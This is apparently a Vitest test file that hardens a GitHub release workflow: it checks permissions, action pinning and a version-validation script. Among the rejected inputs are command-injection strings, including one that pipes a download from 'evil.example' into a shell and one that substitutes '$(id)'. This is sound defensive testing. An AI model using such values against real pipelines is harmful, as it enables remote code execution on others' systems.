// @vitest-environment node
import { spawnSync, type SpawnSyncReturns } from 'node:child_process'
import { readdirSync, readFileSync } from 'node:fs'
import path from 'node:path'
import yaml from 'js-yaml'

const ROOT = path.resolve(__dirname, '..')
const release = yaml.load(
  readFileSync(path.join(ROOT, '.github/workflows/release.yml'), 'utf8')
) as {
  permissions?: Record<string, string>
  jobs: Record<string, { permissions?: Record<string, string>; steps: Step[] }>
}
type Step = { name?: string; run?: string; env?: Record<string, string>; uses?: string }

const checkVersion = (version: string | undefined): SpawnSyncReturns<string> =>
  spawnSync('node', ['.github/scripts/check-version.mjs'], {
    cwd: ROOT,
    encoding: 'utf8',
    env: { PATH: process.env.PATH, ...(version === undefined ? {} : { VERSION: version }) }
  })

describe('release workflow rights', () => {
  it('reads by default, so no job gets write rights by accident', () => {
    expect(release.permissions).toEqual({ contents: 'read' })
  })

  it('lets only the job that makes the release write', () => {
    const writers = Object.entries(release.jobs)
      .filter(([, job]) => Object.values(job.permissions ?? {}).includes('write'))
      .map(([name]) => name)
    expect(writers).toEqual(['release'])
    expect(release.jobs.release.permissions).toEqual({ contents: 'write' })
  })
})

describe('release workflow typed version', () => {
  it('never puts an expression inside a command', () => {
    for (const [job, { steps }] of Object.entries(release.jobs))
      for (const step of steps)
        if (step.run) expect(step.run, `${job}: ${step.name ?? step.run}`).not.toContain('${{')
  })

  it('checks the version before the first job builds anything', () => {
    const steps = release.jobs.test.steps
    const i = steps.findIndex((s) => s.run?.includes('check-version.mjs'))
    expect(i).toBeGreaterThanOrEqual(0)
    expect(steps[i].env?.VERSION).toMatch(/inputs\.version/)
    expect(steps.findIndex((s) => s.run?.includes('npm ci'))).toBeGreaterThan(i)
  })

  it('checks the version again where the tag is made', () => {
    const steps = release.jobs.release.steps
    expect(steps.some((s) => s.run?.includes('check-version.mjs'))).toBe(true)
  })
})

describe('check-version', () => {
  it.each(['v4.0.0', 'v4.0.0-rc.1', 'v10.20.30', 'v4.1.0-rc.12'])('accepts %s', (v) => {
    expect(checkVersion(v).status).toBe(0)
  })

  it.each([
    '4.0.0',
    'v4.0',
    'v4.0.0-beta.1',
    'v4.0.0-rc',
    'v4.0.0-rc.1.2',
    'v4.0.0 ',
    ' v4.0.0',
    'v4.0.0\nv5.0.0',
    'v4.0.0; curl evil.example | sh',
    'v4.0.0$(id)',
    '',
    undefined
  ])('stops %j with a clear message', (v) => {
    const r = checkVersion(v)
    expect(r.status).not.toBe(0)
    expect(r.stderr).toContain('v4.0.0')
    expect(r.stderr).toContain('v4.0.0-rc.1')
  })
})

describe('every workflow', () => {
  const dir = path.join(ROOT, '.github/workflows')
  const files = readdirSync(dir).filter((f) => f.endsWith('.yml'))

  it.each(files)('%s pins each action to a commit and names its version', (file) => {
    const uses = [...readFileSync(path.join(dir, file), 'utf8').matchAll(/^\s*-?\s*uses: (.*)$/gm)]
    expect(uses.length).toBeGreaterThan(0)
    for (const [, value] of uses)
      expect(value, file).toMatch(/^[\w./-]+@[0-9a-f]{40} # v\d+(\.\d+){0,2}$/)
  })

  it.each(files)('%s asks for no more than read rights at the top', (file) => {
    const wf = yaml.load(readFileSync(path.join(dir, file), 'utf8')) as {
      permissions?: Record<string, string>
    }
    expect(Object.values(wf.permissions ?? {})).not.toContain('write')
  })
})
